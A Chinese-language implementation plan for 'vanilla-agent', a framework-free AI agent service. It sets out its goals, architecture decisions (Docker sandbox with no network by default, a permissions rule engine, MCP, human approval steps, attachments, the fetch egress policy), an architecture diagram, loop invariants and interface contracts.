# vanilla-agent 实现规划

> 单一事实来源（source of truth）的实现计划与 TODO 清单。
> 规则（按 CLAUDE.md）：**每个 TODO 项需要单独审批后才能开工**；批准整体计划 ≠ 批准全部 TODO；一次只实现一个 TODO；实现后立即验证并回写状态。
>
> 状态标记：`⬜ 待办` `🔵 进行中` `✅ 完成（含验证）` `⚠️ 受阻` `➖ 决定不做（附 §13 依据，不计入分母）`
> 已完成 TODO 的实现/验证细节与进度日志见 **[docs/progress.md](progress.md)**（当前活动里程碑）与 **[docs/progress-history.md](progress-history.md)**（已收官里程碑的冻结存档）；本文件只保留任务要求、验收标准与勾选状态。
> 当前进度：**95 / 109 TODO 完成**（r3.121）。**M0–M8 收官**（T0.1–T8.6，T7.5 ➖ 取消见 §13-D6）。**M9 Skills 收官**（T9.1–T9.5 ✅）。**M10 Subagents 进行中**（T10.1–T10.3 ✅、**T10.4a ✅** —— 原 T10.4 拆分：前端"TracePanel 侧边栏"改口径为**消息流内折叠子代理**，`todo_write` 为 T10.4b 且经用户明示暂缓，可直接跳 M11）。**M14 附件与图片模态收官**（r3.79 插入，**T14.1–T14.9 ✅**，见 ADR-016）。**M11 MCP 收官**（**T11.1–T11.5 ✅**；手动验收留用户——按 `docs/mcp.md` 接一个真实 server；**r3.106 契约改判**：连接空闲期零协议流量，存活改为按需发现）。**M15 出网策略改造收官**（r3.96 插入，ADR-017：`http_fetch` 改"默认询问 + 名单免卡"；**T15.1–T15.4 全部 ✅**；**手动验收项留用户**：真实 provider 环境跑一次 fetch 全链——在册站免卡、未列站弹卡+session 记住、denied 站批不了）。**M16 沙箱镜像工具链扩容收官**（r3.101 插入：镜像 apt/pip 扩容 + yq Go 版钉版 + `BUILD_PROXY` 构建期代理 + 合同文档/守卫；**T16.1–T16.2 全部 ✅**；真机 `make sandbox-build` + `make test-docker` 全绿）。**M17 工作区浏览页收官**（r3.108 插入：只读浏览/预览/下载 + 沙箱状态/重置；**T17.1–T17.11 全部 ✅**；另两条计划外在册——r3.119 `_discover` quiet×format 互斥修复、r3.120 浏览页/侧栏 UI 微调。下一项：按原序 **M12 T12.1**（hooks 执行面），开 M12 时按维护规则 3 把 M17 各节移入 `progress-history.md`；T10.4b 仍暂缓。本行自此只报**计数 + 里程碑 + 下一项**：逐条 TODO 的验收叙述一律住在进度文件，当前里程碑见 **[docs/progress.md](progress.md)** §1/§2，已收官里程碑（现 M0–M11、M14–M16）见 **[docs/progress-history.md](progress-history.md)**（同一句话有两个作者时，落后的是第二个）。
>
> **r2 变更（2026-11-20）**：skills / tools / subagents / MCP / plugins / permissions / hooks 全部改为**随项目版本管理的配置文件**，不入数据库、不提供服务端修改端点、用户不可改（ADR-015）。里程碑由 13 个增至 14 个（新增 M1 配置层），DB 表由 25 张减至 14 张（删除 11 张配置表）。
>
> **r3 变更（2026-11-20）**：① **开放注册 + 取消 admin 角色** —— `users.role` 删除、无 `/admin/*`、无 `require_admin`；运维动作改走 shell（`SIGHUP` reload、`python -m app.config dump`、`scripts/*.py`），用户侧只留脱敏的 `GET /capabilities`。② **provider 只要 `base_url`/`api_key`/`model_name` + 通用参数，不接 Azure**。③ **凭据只有一把全局 key** ⇒ 新增 `global_hourly_tokens` 账户级熔断与 `sandbox.max_live_containers` 容量护栏（§8.10）。④ 沙箱网络三档可配，**缺省 `none`**；放宽档必须每用户一张自定义网络（跨用户不可达是 T6.4 的验收断言）；`none` 的三条硬要求：镜像预烘焙工具链、网络失败翻译成人话、必须有一条"全程无网冒烟"（§8.4、T6.3/T6.6/T13.7③）。⑤ `session` 授权存活边界维持 thread 内。⑥ 配置变更工作流维持"建议片段"。详见 §13.1 的 D1–D8 追溯表。

---

## 1. 目标与非目标

### 1.1 目标

构建一个 **framework-free**（不引入 LangChain / LlamaIndex / 任何 agent 框架，直接调 provider SDK）的、功能相对完整的 AI agent 服务：

| 能力 | 含义 |
|---|---|
| agent 主循环 | 多轮 tool-use 循环、取消、错误恢复、轮次与预算约束 |
| tools | 声明式工具注册表；内置 read/write/edit/glob/grep/list/bash/http_fetch 等；启用/限额由 `config/tools.yaml` 决定 |
| skills | `config/skills/<slug>/SKILL.md` + frontmatter，progressive disclosure 注入 |
| subagents | `config/agents/<name>.md` 定义，`task` 工具派生子 run，事件回传父流 |
| attachments / 图片模态 | 附件按 thread 上传（multipart，落用户 workspace ⇒ 文件工具可用，ADR-016）；图片附件**每回合按上传先后最多 3 张**进模型图片模态，能力门 = `provider.image_models` 配置声明；带附件的消息必附**清点段**（name/路径/去向——含已进模态的图片，模型看得见像素看不见路径，清单是它调工具的地址来源） |
| MCP | 官方 SDK 作 client，stdio + streamable HTTP，server 清单来自 `config/mcp.yaml` |
| plugins | `config/plugins/<name>/` manifest 打包 skills/agents/tools/hooks/mcp，enable/trust 由 `config/plugins.yaml` 声明 |
| permissions | `config/permissions.yaml` 的 allow/ask/deny 规则引擎 + 权限模式（default/plan/acceptEdits/bypass） |
| hooks | `config/hooks.yaml` 声明 PreToolUse/PostToolUse/UserPromptSubmit/Stop/… 的外部命令与进程内 callable |
| human-in-the-loop | 权限审批、`ask_user` 结构化提问、plan 审批；可跨进程重启恢复 |
| 流式输出 | SSE（事件溯源 + `Last-Event-ID` 断线重放） |
| 前端 | React + Next.js：登录、流式对话、工具卡片、审批交互 |

### 1.2 非目标（v1 明确不做，写下来防止范围漂移）

- **不做配置的服务端可写**：没有任何 API 能增删改 skills/tools/agents/MCP/plugins/permissions/hooks；配置变更的唯一路径是改文件 + 代码评审 + reload。因此也**不做管理控制台页面**（原计划里"推到 v1.1"的那批页面，现在直接出局）。
- 不做水平扩展 / 多节点调度（run supervisor 是进程内 asyncio，见 ADR-014）。
- 不做向量记忆 / RAG / 长期 memory 检索。
- 不做 web search 工具（只有 `http_fetch`）。
- 不做 IDE 插件、CLI 客户端、移动端。
- 不做 k8s 部署、不做 sandbox 内 gVisor/Firecracker 级强隔离（接受 runc + cap-drop 的威胁模型，见 §8.4）。
- 不做 plan-mode 下的 git worktree 隔离（subagent 共享 workspace）。
- 不做 per-user 能力定制（不同用户看到不同 tools/skills）；所有用户共享同一份配置快照。

---

## 2. 决策记录（ADR）

| # | 决策 | 理由 / 代价 |
|---|---|---|
| ADR-001 | **OpenAI SDK + Chat Completions API**，不用 Responses API | 循环与工具语义完全自控、可移植。**provider 形态（§13-D1 已决）**：`config/settings.yaml` 只暴露 `base_url` + `api_key`（值经 `${env:OPENAI_API_KEY}` 引用，**全局唯一一把**）+ `model_name` + 通用默认参数（`temperature`/`max_tokens`/`top_p`/超时/重试/`allowed_models`）。三个 chat scalar 是**三态**（T4.3 起）：给数字=发这个值、写 `null`=请求里不出现该参数、缺省=`1.0`/`null` —— 现下有的模型只要 `temperature` 出现就 400，没有 `null` 这一档，§4 里"None 表示不发"的语义就无法从配置表达。**不做 Azure OpenAI 专用分支** —— api-version query、deployment 路由、AAD/Entra token 刷新都不实现；要用 Azure 就前面挂一层 OpenAI-compatible 网关。代价：Azure-only 用户需要自备转换层，我们不承担那部分鉴权复杂度。reasoning item、内置 web search 等同样自己做或不做（不在范围内）。SDK 已在 venv（`openai 3.51`）。 |
| ADR-002 | **事件溯源为核心**：`event_log` 是唯一真相流 | SSE、持久化、HITL 等待、断线重放、subagent 事件转发、trace inspector、调试全部复用同一模型。代价：需要 retention/compact 策略。 |
| ADR-003 | **SQLite + 手写迁移**（stdlib `sqlite3`，不引 Alembic） | WAL + `busy_timeout` + 单写者 executor 足够这个规模。要求 SQLite ≥ 3.37（UPSERT + JSON1），部署环境不满足即 fail fast。**入库的只有运行时事实**（对话、run、事件、工具调用、中断、用量、审计）。 |
| ADR-004 | **多用户 + cookie session + 开放注册，且没有 admin 角色**（用户选定，r3 修订） | `users`/`sessions` 表、HttpOnly `SameSite=Lax` cookie + double-submit CSRF token、口令用 stdlib `hashlib.scrypt`（零依赖、memory-hard）。**`users.role` 取消**：能力全在文件里（ADR-015），应用内不存在"能改配置的角色"，所以 admin 是个空概念 —— 有 shell 的运维才是配置的唯一变更者，那是部署身份不是应用角色。`users.status`(active/disabled) 保留，只由运维 CLI 改（滥用注册时需要能关掉账号）。所有用户**共享同一份能力快照**，隔离的是 thread/消息/用量/workspace。<br>**连带后果（必须正视）**：开放注册 + 沙箱 bash + 只有一把 provider key ⇒ 任何互联网访客注册后就能消耗同一账户的钱与宿主的内存。护栏见 §8.10/§8.11（per-user 预算 + 全局容器上限 + 注册限速），默认值按部署环境的可用内存核定。 |
| ADR-005 | **Docker 沙箱执行**（用户选定） | 每 workspace 一个**长生命周期**容器（保留 cwd/env/已装包等状态），命令走 `docker exec`；`--cap-drop ALL`、`no-new-privileges`、`--memory/--cpus/--pids-limit`、`--tmpfs /tmp`、idle TTL 回收；用 container **label** 而非 name 做重启对账。经 `asyncio` 子进程调 `docker` CLI，**不引入 docker-py**。要求 Docker Engine（支持 user-defined bridge 与 `--internal`）+ cgroup v2。**启动姿态由 env `SANDBOX_MODE` 决定（T6.8 对 blanket 措辞的成形偏离，docs/sandbox.md §5）**：`auto`（缺省）探测失败即降级为"无沙箱"——服务照常起、容器类工具逐次回答 `sandbox_unavailable`、日志 ERROR 指名原因；这是 fail-closed 的降级（少的是能力不是保证：该在容器里跑的东西一个字节都不落宿主）。`required` 才是本节原话的"不满足即 fail fast"（隔离或不活）；`off` 连探测都不做（hermetic 测试门）。探测在 boot 完成（`Runtime` 是 frozen 值对象），lifespan 跑 `reconcile(boot=True)` + housekeeping。<br>**网络（§13-D5 + D8 已决：默认最严）**：`settings.sandbox.network_mode` 三档 —— **`none`（默认，r3 改判：连内部 DNS 都不要，跨用户/网关/metadata 全部物理不可达）** / `internal`（自定义网络加 `--internal`，只能同网内）/ `per_user_bridge`（每用户一张自定义 bridge，可出网；部署者显式改配置 + `kill -HUP` 才生效）。两条验收要求：(1) 绝不用默认 `bridge` 网络 —— 同网段容器互通，会打破跨用户隔离；(2) 网络模式变更 = 配置变更（走文件 + reload），不做运行时协商。<br>**镜像源必须可配置**：不少部署环境需要 mirror 才能拉镜像/装包（dockerd `registry-mirrors`、`PIP_INDEX_URL`、apt mirror、uv `[[index]]`），因此 mirror 走 `settings.sandbox.*` 注入（T6.3），且构建失败的报错必须指名失败的源，而不是只抛 docker 退出码。<br>**缺省 `none` 的设计后果（不是小事，T6.3/T6.6 要落实）**：容器**运行时**完全无网 ⇒ agent 不能 `pip install`/`npm install`/`git clone` 任何东西 ⇒ 沙箱镜像必须**预烘焙**工具链（coreutils/git/rg/jq + 一组常用 Python 包），"加一个依赖"变成"改 Dockerfile + `make sandbox-build`"这一配置级动作。注意 **build 期与运行期是两件事**：`docker build` 走 dockerd 自己的网络，`--network none` 只约束运行期 —— 别把两者混在一条配置里。同时 `none` 下"网络不可达"是**预期行为而非故障**，bash 工具与错误信息必须能把它解释清楚（见 T6.6），否则用户只会看到一堆诡异的 socket 超时。<br>**放宽到出网档的已知代价（写成部署前提，应用层不假装解决）**：沙箱会落在部署环境的同一网段 ⇒ 可达路由器管理页、NAS、内网 HTTP 服务等；配合 prompt injection 即成内网 pivot 与数据外泄通道。云主机还需 route/防火墙挡 `169.254.169.254`。缺省 `none` 就是为了把这条整体移出默认状态；要放宽就是改配置 + `kill -HUP`，即"每一次开网络都是一次有记录的配置变更"。 |
| ADR-006 | **文件工具在 host 侧操作 bind mount 目录** | 与容器 `/work` 是同一份字节，host 侧 realpath 约束即可，比每次 `docker exec cat` 快且好测；bash/脚本类留在容器内。 |
| ADR-007 | **MCP 用官方 `mcp` SDK**（用户选定）+ 自写 adapter | 协议生命周期（initialize / tools·list / tools·call / elicitation / sampling）由成熟实现负责；我们只做 `MCPBridge → ToolRegistry` 的命名与权限映射 `mcp__<server>__<tool>`。**server 清单来自 `config/mcp.yaml`，工具目录只在内存里**（启动时 connect + `tools/list`，不入库）。**依赖与导入面的既定事实**：`mcp` 拉入 `pyjwt[crypto]`→`cryptography`、`cffi`、`sse-starlette`、`python-multipart`、`jsonschema`、`mcp-types` 等（本仓库因此从 37 包增至 61 包）；且 SDK 的 client 包在模块级就 import 了 server 包（`mcp/client/client.py` → `client/_memory.py` → `from mcp.server import Server`），因此任何 client 用法都会把整个 `mcp.server` 代码树载入本进程。**结论**：不使用 server 侧的*功能*，但不要用 import 图去"证明"这一点（该约束不可执行，故不设守卫用例）；口径落在两条可评审的约定上 —— (1) 不实现、不挂载我们自己的 MCP server（真要写时另行评审：那时 `mcp.server.request_state` 的 AESGCM key 才成为我们要管理的密钥），(2) `cryptography` 只作传递依赖，不进 `pyproject` 的直接依赖列表、不被 `app/**` import。 |
| ADR-008 | **Skills / Subagents = Markdown + YAML frontmatter，放在 `config/` 下** | 与 Claude Code 习惯一致，纯文本可版本管理；skill 正文按需注入（progressive disclosure），系统提示只带 name/description/when_to_use。 |
| ADR-009 | **Permissions = 规则引擎（读自 `config/permissions.yaml`）** | pattern grammar `ToolName` / `ToolName(<principal>)`，效果优先级 **deny > ask > allow**（不看特异性），叠加 mode preset 与 tool 的 `read_only`/`destructive` 默认值。授权范围只保留 **`once` / `session`** 两档，且**用户侧既没有 `always`、也没有任何“替代方案”**：`always` 意味着写配置，与 ADR-015 冲突，而“去改配置文件”不是产品功能——变更发生在产品之外（编辑 `config/permissions.yaml` + `kill -HUP`），由运维做。原 T7.5 的“建议规则片段”渲染因此取消（§13-D6）。**边界只挡配置的身份**：`rule_source` 的 `file:line`、配置文件名、schema 与 YAML 形状不进用户可见面；规则 `note` 与 `grant_pattern` 相反，它们是**解释通道**——为“拦下的是什麼、记住的是什麼”而写，会被用户与模型读到。 |
| ADR-010 | **Hooks = 外部命令 + 进程内 callable** | 命令型（stdin JSON、stdout JSON、`exit 2` 即 block）安全面小、可跨语言；callable 型只允许来自 **trusted 插件**（in-process 即 service 权限）。声明来源 `config/hooks.yaml` + 插件 manifest。超时策略可配 `on_timeout: block\|allow`。 |
| ADR-011 | **Plugins = 仓库内资源包 + enable/trust 分离** | manifest 声明 skills/agents/mcp/tools/hooks；`enabled` 控制装配、`trusted` 才允许进程内 Python entry point。两者都写在 `config/plugins.yaml`，**只有改文件（运维/代码评审）能变更** —— r3 起系统里没有 admin 角色，因此 `trusted` 不是"管理员在 UI 里点的勾"，而是一个需要评审的提交内容。reload = 配置快照原子替换，不中断在跑的 run；**provider 凭据也随代际换** —— `ModelClient` 按快照代际引用计数持有（T5.2a `app/agent/assembly.py`），所以改 `api_key`/`base_url` 后 SIGHUP 即生效，而在跑的 run 继续用它出生那一代的 client（不变量#6 的另一半：凭据属于快照，不属于进程）。触发方式是 **SIGHUP 或重启**（不再有 HTTP reload 端点，理由见 §7）。 |
| ADR-012 | **HITL = 统一 `interrupt` 表 + run 状态机** | 权限审批 / `ask_user` / plan 审批 / MCP elicitation 共用一套持久化 + `asyncio.Future` + timeout + 重启后可 resolve 的机制。**中断的事实入库（`interrupt` + `event_log`），中断的效果不入库**（`session` 授权只在进程内 TTL 表；T8.4 的 thread mode 切换同理，住 `ThreadModeStore`）。 |
| ADR-013 | **前端 Next.js（App Router）+ TS + Tailwind，自写 SSE reader**（用户选定 v1 范围：聊天 + 审批） | 需要 POST header（CSRF/session）所以不用原生 `EventSource`，用 `fetch` + `ReadableStream` 自解 SSE 帧；事件类型由后端 pydantic JSON Schema 生成 TS，避免手写漂移。 |
| ADR-014 | **单节点部署** | run 状态在进程内，重启靠 `event_log` + `interrupt` 恢复；跨节点需要外部队列，不在 v1。reload 语义也因此天然是"本进程"。 |
| **ADR-015** | **config-as-code：装配面 = 仓库文件，DB 只存运行时事实，服务端不接受配置写入**（用户选定） | 一句话原则：**"agent 能做什么"进 git，"agent 做了什么"进 SQLite。** 收益：能力变更天然可评审、可回滚、可 diff；启动即可确定完整能力面（skills/tools/MCP/plugins/hooks/permission rules 全在 `ConfigSnapshot` 里），`config-check` 能在 CI 抓到"skill 引用了被关掉的工具"这类错；DB schema 大幅瘦身（25→14 表），去掉自研 at-rest 加密与主密钥管理（注意：`cryptography` 仍经 `mcp→pyjwt[crypto]` 作为**传递依赖**存在，但不再是我们的直接依赖，也不被 `app/**` 使用 —— 见 ADR-007）；不存在"配置被运行时篡改导致提权"的攻击面（除了文件本身）。代价（三条均已确认接受）：改配置要 reload/重启（SIGHUP，见 §7）；无法 per-user 定制；**provider 花费无法按用户区分 —— 只有一把全局 key（§13-D2），所以账户级隔离靠 per-user token 预算兜底（§8.10），不是靠凭据**。**新增的信任边界：`config/` 目录的文件权限**（§8.7）。 |
| **ADR-016** | **附件 = workspace 单一所有者 + staged 上传通道 + 每回合 ≤3 张图片进模态（能力配置声明）**（用户选定 2026-12-14） | 流程：`POST /threads/{id}/attachments` 先把字节落进 `data/workspaces/<user>/attachments/<thread_id>/<attachment_id>/<sanitized_name>`（容器里就是 `/work/...`，ADR-006 ⇒ 文件工具与 bash 天然可消费，不需要第二条通道），`attachment` 表记 staged→consumed 生命周期；`POST /messages` 以**保序数组**引用附件 id 并消费（写 `message_part` 的 `image`/`file` 行，`artifact_id` 留空）。**不复用 `artifact` store**：它是内容寻址全局去重（`sha256` UQ），两个用户上传同字节会撞约束，且 `artifacts/` 不在 workspace 内、工具看不见 —— 附件的事实是 workspace 文件，不是仓库工件。**图片模态两条口径（用户已定）**：① **每回合计** —— 本次发送的 user 消息里按上传先后取最多 `max_images_per_message`（默认 3）张进 image parts，历史回合不重挂（渲染成 `<file path=…>` 文本行，模型需要时用工具再读）：成本有界，且"早回合占掉后面名额"这种反直觉不会发生。**附件清单段随消息走**（用户补充 2026-12-14）：只要本次消息带附件，模型可见文本里就注入一段附件清单，逐个列 name / media_type / size / workdir_path 与**去向**（`已进图片模态` / `超出 N 张上限未注入，可用文件工具读` / `非图片文件`）——动机不止"超限落选会让附件隐身"：**进了模态的图片，模型看得见像素却看不见文件名与路径**，没有清单它不知道该拿哪个路径去调 `read_file`/bash。清单由 `render_history` 从 part 行现算（行是事实、渲染是唯一作者），在世开局轮与重放逐字节一致的守卫同样覆盖它；能力门降级（非 vision 模型）时清单就是模型唯一的知晓渠道；② **能力声明** —— `provider.image_models` 名单外的模型一律降级为文本，不拿 provider 的 400 当探测手段（空名单 = 谁都不发图，与 DeepSeek 类非视觉端点的现实对齐）。字节每次从 workspace 读 ⇒ **附件是可变的文件，不是不可变快照**：模型可用 write/bash 改它，历史渲染跟随改动；sha256 只在上传时记作审计，不做双份拷贝（双写一致性的代价高于"回放字节钉死"的价值，而 `/work` 可编辑正是本功能的题中之义）。代价（均已确认接受）：开放注册 ⇒ 磁盘是新的滥用面（staged 洪水不烧 token），首线防线是每文件/每消息限额 + 类型嗅探（magic bytes，不信客户端自报）+ staged TTL 清理（T14.4），per-user 磁盘预算留给部署复核（与 T13.4 同族）；不做病毒扫描，执行面仍由沙箱与权限引擎挡（§8.4）；文件工具读上传内容仍走 `<untrusted>` 包裹（不变量#5），进模态的字节本身不经文本通道 |
| **ADR-017** | **http_fetch 出网 = "默认询问 + 名单免卡"（用户选定 2026-12-18，修订 ADR-009 的门形）** | `allowed_domains` 从"准入名录"降为 **pre-approved 免卡名单**；新增 `unlisted: ask|deny`（缺省 **ask**）决定未列名单的公网目标是弹卡问人还是硬拒；新增 `denied_domains` 硬拒名单优先级最高（治"有公网 IP/域名的内部服务"——地址检查挡不住的那类）。保留不动：scheme 限制、每跳地址检查（私网/回环/link-local/元数据一律拒，**免卡名单也不赦免**）、重定向逐跳重查、响应尺寸/超时上限、untrusted 包裹、`read_only=False` 姿态。理由：域名名录在运维规模上不可维护、在安全语义上也不是真边界——真边界是"地址空间的结构性拒绝 + 每次新目的地由人决定"（session grant 已提供按 host 的记忆）。**前置条件**：rebinding 残差（§13.2-12）由 T15.1 connection pinning 关闭后，`unlisted` 缺省才翻到 ask；bypass 模式下 ask 自然放行（D8 的双重要求不变，非新增面）。`unlisted: deny` + 空名单 = 逐字节复刻 ADR-009 旧姿态，随时可退。 |

---

## 3. 架构总览

```
仓库版本管理（运维/评审唯一写入路径）              运行时进程（只读）
┌───────────────────────────────────┐   ┌──────────────────────────────────────────┐
│ config/                           │   │ ConfigLoader → ConfigSnapshot (immutable) │
│   settings.yaml   tools.yaml      │──▶│   version, sources[sha256], 合并后视图     │
│   permissions.yaml hooks.yaml     │   │   ├ ToolRegistry      ├ SkillIndex        │
│   mcp.yaml        plugins.yaml    │   │   ├ AgentIndex        ├ HookBus           │
│   skills/<slug>/SKILL.md          │   │   ├ MCPPlan(+已连工具) ├ PermissionsPolicy│
│   agents/<name>.md                │   │   └ 原子替换；run 持有旧引用 → 不撕裂      │
│   plugins/<name>/.vanilla-plugin/ │   └──────────────────────────────────────────┘
└───────────────────────────────────┘                     ▲ kill -HUP <pid>（运维触发，无 HTTP 端点）

                         ┌────────────────────────── web/ (Next.js) ─────────────────────────┐
                         │  /login  /chat(thread)  [ToolCard] [ApprovalDialog] [SubTrace]    │
                         └───────▲───────────────────────────────────────────┬───────────────┘
                    REST/JSON    │        SSE (event stream, Last-Event-ID)   │ resolve(once/session)
┌────────────────────────────────┴───────────────────────────────────────────▼────────────────────────┐
│ service/ (FastAPI, 单进程 asyncio)                                                                     │
│  api/  auth(register,login) │ threads │ runs │ messages │ stream │ interrupts │ usage │ capabilities │
│    └───────────────────────────────────────┬─────────────────────────────────────────────────────────│
│  agent runtime (RunManager → RunTask)      │                                                         │
│    loop: ContextBuilder(snapshot) → ModelClient → 解析流 → tool_calls?                                 │
│              │                     │             │                                                   │
│              │                     │             ▼                                                   │
│   ┌──────────┴────────┐   ┌────────┴────────┐  ToolDispatcher                                        │
│   │ ContextBuilder    │   │ ModelClient     │   ├ PermissionEngine ← snapshot.permissions            │
│   │  system prompt    │   │  (openai SDK)   │   │   + SessionGrantStore(内存 TTL)                    │
│   │  skills index     │   │  + Scripted fake│   ├ HookBus ← snapshot.hooks                           │
│   │  tool catalog     │   └────────┬────────┘   └ ToolRegistry ← snapshot.tools                      │
│   │  compaction       │            │ deltas                │ results/artifacts                       │
│   └───────────────────┘            ▼                       ▼                                         │
│                             EventRecorder ──→ event_log(SQLite) ──→ EventStream(SSE fan-out)          │
│                                    ▲                                                                │
│                    interrupt 表 ───┘  (awaiting_input；跨重启可 resolve)                               │
│  workspace/ (per-user 目录 + 路径约束)      sandbox/ (docker exec | local | fake)                     │
└──────────┬────────────────────────────────────────────────────────────────────────────┬─────────────┘
           │ SQLite (WAL)：只存运行时事实                                                  │ docker CLI
   ./data/vanilla.db, ./data/artifacts/             container per workspace（默认无网络）
                          -v ./data/workspaces/<user>:/work  --network none（放宽才建 va-net-<user>）
```

主循环不变量（每个都要有对应测试，见 §10）：

1. **单一 writer**：run 的消息与事件只能由该 run 的 task 产生；subagent 事件带 `source_run_id` 汇入父 thread 流。（T10.3 落地形态：子的事件仍只由子写、`run_id` 仍是子、`seq` 仍是子自己的序列，`source_run_id` 写**派生它的那个 run**；`?run_id=父` 的流因此"看到子流"是读侧一个谓词，不是复制行——见 §4 `app/agent/forward.py`。）
2. **事件单调递增 seq**：`event_log.id`（全局 rowid，SSE cursor）+ `(run_id, seq)`（run 内有序，重放用）。
3. **可取消**：`cancel_requested` 检查点在每个 await 边界；模型流与 `docker exec` 都要响应 `CancelledError`。
4. **中断不丢状态**：`awaiting_input` 的 run 只依赖 DB 行，进程重启后仍可被 resolve 并继续。
5. **输出不可信**：tool 结果、`http_fetch`、MCP 返回一律标注 untrusted 并做注入加固（§8.5）。
6. **配置快照不可变且被 run 引用**：run 全程使用启动时的 `ConfigSnapshot`；reload 只影响新 run。任何"运行中发现配置不一致"的分支都不存在。
7. **服务端零配置写入**：不存在写 `config/` 的代码路径；进程对 `config/` 只读挂载或属主非服务账号。

---

## 4. 核心契约

> 这些是模块之间的接缝。先定契约、再填实现，保证每个 TODO 可独立验证。

```python
# app/config/snapshot.py —— r2 新增的核心对象
class ConfigIssue(BaseModel):
    level: Literal["error","warning"]
    source: str          # "config/permissions.yaml:41"
    path: str            # "rules[3].effect"
    message: str

class ConfigSnapshot:
    version: int                              # 单调递增，写进 run.params_json 便于复现
    loaded_at: datetime
    sources: list[tuple[str, str /*sha256*/]] # 哪些文件组成了这份配置
    settings: Settings     # provider/model/温度/max_turns/预算/sandbox 限额/能力位（default_mode 归 permissions，T7.1）
    tools: ToolConfig      # 内置工具 enabled + timeout + max_result_bytes + 参数上限
    permissions: PermissionsConfig  # default_mode, rules[], mode preset, policy(禁 bypass 等)
    hooks: HookConfig      # event → matcher → command|python, timeout, on_timeout
    mcp: MCPConfig         # servers[], connect 超时, tool 目录刷新策略
    plugins: PluginsConfig # name/path/enabled/trusted
    skills: SkillIndex     # slug → 元数据 + 正文路径 + 内容 hash
    agents: AgentIndex     # subagent 定义
    issues: list[ConfigIssue]
    def validate(self) -> list[ConfigIssue]: ...   # 收集全部问题，不抛异常（供 CI / config-check）

async def load_config(root: Path) -> ConfigSnapshot        # error 非空则拒绝启动（除非 CONFIG_PERMISSIVE=1）
class ConfigStore:  # 持有当前 snapshot；swap() 先构建+校验新快照，全绿才原子替换；失败保留旧的
    current: ConfigSnapshot
    async def reload(self) -> ReloadReport

# —— 配置文件到资源的贡献关系（合并优先级）——
# settings.yaml 默认  <  plugins/<name>/* 贡献  <  *.local.yaml 覆盖（仅 CONFIG_ALLOW_LOCAL=1）
# permission rules：所有来源并集，deny 永远赢；插件不得声明 bypass，也不得覆写
#   permissions.yaml 里的 policy 段（那是运维声明的硬约束，不存在"运行时管理员"能改它）。
# 同名冲突（skill slug / tool name / mcp server name / hook matcher）→ error，不允许静默覆盖。

# app/agent/events.py —— 事件信封（所有对外流式都用它；T5.1 落地，§7 的帧即它的 JSON）
class Event(BaseModel):
    v: Literal[1]
    seq: int                 # run 内单调
    cursor: int              # event_log.id = SSE Last-Event-ID
    ts: datetime
    thread_id: str          # id 一律用 TEXT 正典形式（`db/_common.as_entity_id` 归一
    run_id: str             #   UUID|str → str）；早期草图的 UUID 类型会让每次转换都要解析，
                            #   而 TS 侧两种写法都是 string —— T5.1 按存储形式定
    source_run_id: str | None   # T10.3 落地口径：子的每一帧指向**派生它的那个 run**（=它汇入
                                #   哪条流），而非指向自己——`run_id` 已经是子，重复一遍就是
                                #   一个事实两个作者；父写的 `subagent.*` 两帧此字段为 null，
                                #   子的 id 在 payload 里。见 §4 forward.py 与 §3 不变量#1。
    type: EventType
    payload: dict

class EventType(StrEnum):
    # 值 = SSE 的 `event:` 字段，点分小写，发布后不改名（前端 reducer 按 value 匹配）
    RUN_STARTED = "run.started"
    RUN_STATUS = "run.status"
    RUN_FINISHED = "run.finished"
    RUN_FAILED = "run.failed"
    RUN_CANCELLED = "run.cancelled"
    MESSAGE_STARTED = "message.started"
    TEXT_DELTA = "text.delta"
    THINKING_DELTA = "thinking.delta"
    MESSAGE_COMPLETED = "message.completed"
    MESSAGE_STEERED = "message.steered"   # T8.6：这些 user 行进入了下一轮请求
    TOOL_CALL_STARTED = "tool_call.started"
    TOOL_ARGS_DELTA = "tool_call.args_delta"
    TOOL_CALL_COMPLETED = "tool_call.completed"
    TOOL_CALL_FAILED = "tool_call.failed"
    PERMISSION_REQUESTED = "permission.requested"
    PERMISSION_RESOLVED = "permission.resolved"
    INTERRUPT_RAISED = "interrupt.raised"
    INTERRUPT_RESOLVED = "interrupt.resolved"
    HOOK_STARTED = "hook.started"
    HOOK_FINISHED = "hook.finished"
    HOOK_BLOCKED = "hook.blocked"
    SUBAGENT_STARTED = "subagent.started"
    SUBAGENT_FINISHED = "subagent.finished"
    CONTEXT_COMPACTED = "context.compacted"
    USAGE = "usage"
    ERROR = "error"
    HEARTBEAT = "heartbeat"
# 注 1：不再有 CONFIG_CHANGED 之类事件；reload 由运维经 SIGHUP 触发（无 HTTP 端点，见 §7）。
# 注 2：必须写成 `MEMBER = "value"` 形式 —— T5.3 的 JSON Schema 生成依赖 StrEnum 的 value，
#       裸成员列表（`A, B, C`）在 StrEnum 下不是合法枚举定义，会生成空 union 并让"漂移即失败"崩在这里。

# app/agent/model.py —— 一次调用 = 一个 assistant turn（非整段对话）
class ModelClient(Protocol):
    async def stream(self, req: ModelRequest) -> AsyncIterator[ModelEvent]: ...
    # 调用即发请求（异常在此刻抛出）；返回的流按 §"流契约"终止。

class ModelRequest:   # ContextBuilder(T4.3) 产出、loop(T4.4) 透传
    model: str; messages: tuple[ModelMessage, ...]; tools: tuple[ModelTool, ...] = ()
    temperature: float | None = None; top_p: float | None = None; max_tokens: int | None = None
    # 三 scalar 用 None 表示"不发这个参数"（部分模型发了就 400），不是"发默认值"
    # 形状自校验（ModelShapeError，非 AppError 子类）；summary() 脱敏可入库/打日志
# ModelMessage.role = system|user|assistant|tool；assistant 必须有 content 或 tool_calls
# 工具参数全程是 JSON **文本**（不解析），坏 JSON 是 loop 要分类的失败，不是传输层的
# 工具调用历史完整性（未答/多余 result）**可查不拒构造**：被取消的 run 的历史就是这个形状

class ModelEvent = TextDelta | ReasoningDelta | ToolCallDelta | UsageDelta | Stop(reason)
# 流契约：若干内容 delta（+ 任意 UsageDelta，**替换语义**=本次请求绝对总量非增量），
#   末尾**恰好一个** Stop；Stop 之后不得有事件；无 Stop 即 `ModelStreamError`
#   —— "这轮到底结束了没"决定 run 可否续，故强制而非口头约定
# 取消 = `asyncio.CancelledError` 在 await 边界抛出（不变量#3），永远不伪装成 Stop

class ModelTurn:      # fold_model_events / fold_model_stream 把事件流装配回一轮
    text; reasoning; tool_calls: tuple[ModelToolCall, ...]; usage; stop: StopReason
    # stop 必非空（未终止的轮流到 fold 里就是异常，不是一个缺 reason 的值）
    is_empty → loop 先判空再决定重发/失败；to_assistant_message() 拒空轮
    # 拼接归属：ToolCallDelta 按 index 交错装配在此完成，故 T4.2 只做 chunk→delta 翻译

